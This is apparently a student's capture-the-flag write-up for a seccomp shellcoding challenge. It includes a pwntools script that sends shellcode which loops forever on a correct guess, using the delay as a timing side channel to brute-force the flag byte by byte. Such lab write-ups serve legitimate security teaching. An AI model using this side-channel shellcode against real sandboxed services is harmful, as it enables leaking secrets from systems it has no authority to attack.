# seccomp-1

After some static analysis in Binary Ninja, you can easily see that this is a shellcoding challenge.  Any shellcode read into the buffer will be called, and seccomp rules block some things that I didn't bother to check.  Turns out, I probably should have checked, because the way I did this was apparently way harder than it needed to be.

I essentially repurposed Dr. O'Connor's demo script to use a side channel attack to leak the flag.  It took a very long time to actually get the flag, but it worked.

```py
def try_letter(pos, byte):
    p = start()
    shellcode = asm(f'''
                mov rdi, [rsp+8]
                loop:
                  xor r11, r11
                  mov r11b, byte [rdi-1+{pos}]
                  cmp r11, {byte}
                  je loop
                ''')

    p.sendline(shellcode)

    try:
        p.recvline(timeout=3)
        log.warn(f"Matched {byte} at position {pos}")
        p.close()
        return True
    except:
        p.close()
        return False
```

If the byte provided matches the byte in the same position in the flag, the program will enter an infinite loop.  You can use this to brute-force the entire flag.  Apparently, none of this was necessary because the `write` syscall was never blocked by `seccomp`.  Cody's solution is much more intelligent.
